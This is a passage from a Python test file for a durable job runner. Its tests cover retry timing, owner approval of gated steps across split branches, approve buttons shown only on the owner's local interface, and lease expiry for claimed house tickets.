[[step]]
id = "y"
run = "exit 75"
retry = {{ on = ["transient"], every = "1h", for = "24h" }}
[[step]]
id = "j"
run = "cat"
"""
    rec = _post(tmp_path, toml, name="fan")
    t0 = time.time()
    (out,) = R.run_due(now=t0)
    assert out["state"] == R.WAITING and out["reason"] == R.OWNER and out["ask"]["step"] == "x"
    assert out["ask"]["not_before"] == pytest.approx(t0 + 3600, abs=5)
    after = R.approve(rec["id"], now=t0 + 10)
    assert after["state"] == R.WAITING and after["reason"] == "transient"
    assert after["until"] == pytest.approx(t0 + 3600, abs=5)
    assert R.wake_due(t0 + 3599 - 5) == []
    assert R.wake_due(t0 + 3601 + 5) == [rec["id"]]


def test_approve_without_a_request_refuses_two_waiting_branches_and_says_what_it_approved(
        tmp_path, cfg_dir, capsys):
    """source: live review of feat/durable-jobs-j3, 2026-10-15 (L10: approve without --request says what it approved; refuses when more than one ask is open)"""
    out_dir = _outside(tmp_path)
    toml = f"""name = "fan"
[[step]]
id = "fan"
split = ["x", "y"]
join = "j"
[[step]]
id = "x"
run = "echo x >> {out_dir}/log"
[[step]]
id = "y"
run = "echo y >> {out_dir}/log"
[[step]]
id = "j"
run = "cat"
"""
    rec = _post(tmp_path, toml, name="fan")
    (out,) = R.run_due()
    assert out["ask"]["step"] == "x" and out["ask"]["also_waiting"] == ["y"]
    assert _approve(rec["id"]) == 1
    assert "more than one branch waits on you (x, y)" in capsys.readouterr().err
    assert _approve(rec["id"], out["ask"]["request"]) == 0
    said = capsys.readouterr().out
    assert f"approved {out['ask']['request']} — step x: echo x >> {out_dir}/log" in said
    (again,) = R.run_due()
    assert again["ask"]["step"] == "y" and again["ask"]["also_waiting"] == []
    assert _approve(rec["id"]) == 0                             # one ask open: no request needed
    assert f"step y: echo y >> {out_dir}/log" in capsys.readouterr().out
    (done,) = R.run_due()
    assert done["state"] == R.DONE and sorted(_lines(out_dir / "log")) == ["x", "y"]


def test_the_face_settles_a_row_only_on_the_servers_answer(tmp_path, cfg_dir, monkeypatch):
    """source: live review of feat/durable-jobs-j3, 2026-10-15 (M7: the row settled on the click, even when the answer was refused)"""
    from tests.test_serve_face import _fake_state
    from xlii.serve_face import FaceServer

    monkeypatch.setattr(R, "spawn_runner", lambda jid: 0)
    prev_listener, prev_guard = R.set_answer_listener(None), R.set_answer_guard(None)
    try:
        server = FaceServer(boot=SimpleNamespace(state=_fake_state(tmp_path)))
        sent: list[dict] = []
        server.send = sent.append
        rec = _post(tmp_path, _gated_toml(tmp_path))
        (out,) = R.run_due()
        con = FakeConsole()
        _jobs_handler(f"/jobs approve {rec['id']} --request r-00000000", {"console": con})
        (refused,) = [e for e in sent if e.get("type") == "job_answered"]
        assert refused["ok"] is False and "not the open one" in refused["text"]
        _jobs_handler(f"/jobs approve {rec['id']} --request {out['ask']['request']}", {"console": con})
        answered = [e for e in sent if e.get("type") == "job_answered"][-1]
        assert answered["ok"] is True and answered["verdict"] == "approved"
        assert answered["request"] == out["ask"]["request"] and "step write" in answered["text"]
    finally:
        R.set_answer_listener(prev_listener)
        R.set_answer_guard(prev_guard)


def test_only_the_owner_local_face_gets_buttons(tmp_path, cfg_dir):
    """source: live review of feat/durable-jobs-j3, 2026-10-15 (M7: preview grants and remote glass or phone sittings must not answer)"""
    from tests.test_serve_face import _fake_state
    from xlii.serve_face import FaceServer

    prev_listener, prev_guard = R.set_answer_listener(None), R.set_answer_guard(None)
    try:
        server = FaceServer(boot=SimpleNamespace(state=_fake_state(tmp_path)))
        sent: list[dict] = []
        server.send = sent.append
        rec = _post(tmp_path, _gated_toml(tmp_path))
        R.run_due()

        server._client_glass, server.glass_grant_mode = True, "preview"
        assert server._owner_asks_tick(force=True) == 0           # a preview grant gets nothing
        server.glass_grant_mode = "full"
        assert server._owner_asks_tick(force=True) == 1
        assert sent[-1]["answerable"] is False                     # remote glass: no buttons
        with pytest.raises(R.JobRunError, match="remote glass sitting"):
            R.approve(rec["id"])                                   # and no answer from it
        server._client_glass = False
        server.view_posture = "phone"
        server._replay_owner_asks()
        assert server._owner_asks_tick() == 1 and sent[-1]["answerable"] is False
        server.view_posture = "desk"
        server._replay_owner_asks()
        assert server._owner_asks_tick() == 1 and sent[-1]["answerable"] is True
        assert R.approve(rec["id"])["state"] == R.QUEUED            # the owner-local face answers
    finally:
        R.set_answer_listener(prev_listener)
        R.set_answer_guard(prev_guard)


def _lease_like(board, ticket, **change):
    ticket.claim_lease.update(change)
    (board.claimed_dir / f"{ticket.id}.json").write_text(ticket.dump())


def test_house_ticket_expiry_reads_the_claimant_like_a_lease(tmp_path, cfg_dir):
    """source: spec proposals/durable-jobs.md decision 9 — a house job's lease is its record's lease (pid reuse, reboot, another host, a live claimant)"""
    board, cfg = _board(tmp_path)
    reused = _house(board, "reused")
    _lease_like(board, reused, pid_start="1")                       # our pid, another process's start time
    rebooted = _house(board, "rebooted")
    _lease_like(board, rebooted, boot_id="another-boot")
    far = _house(board, "far")
    _lease_like(board, far, host="elsewhere.invalid", expires_at=time.time() + 300)
    live = _house(board, "live")                                    # this process, really
    from xlii.farm import Ticket

    farm_t = Ticket.make(job="explore", task="farm")
    board.post(farm_t)
    farm = board.claim(farm_t.id, "node")
    _lease_like(board, farm, pid=_dead_pid())                       # stale, but not a house ticket

    R.runs_root().mkdir(parents=True)
    rep = JR.run_pass(cfg, runner="runner", now=time.time() + 1)
    assert sorted(rep.reopened) == sorted([reused.id, rebooted.id])
    assert board.get(far.id)[0] == "claimed" and board.get(live.id)[0] == "claimed"
    assert board.get(farm.id)[0] == "claimed"                       # run_pass never touches it
    rep = JR.run_pass(cfg, runner="runner", now=time.time() + 301)
    assert rep.reopened == [far.id]                                 # another host: by its TTL
    rep = JR.run_pass(cfg, runner="runner", now=time.time() + 30 * 86400)
    assert rep.reopened == [] and board.get(live.id)[0] == "claimed"   # alive: held, however long
    assert board.get(farm.id)[0] == "claimed"
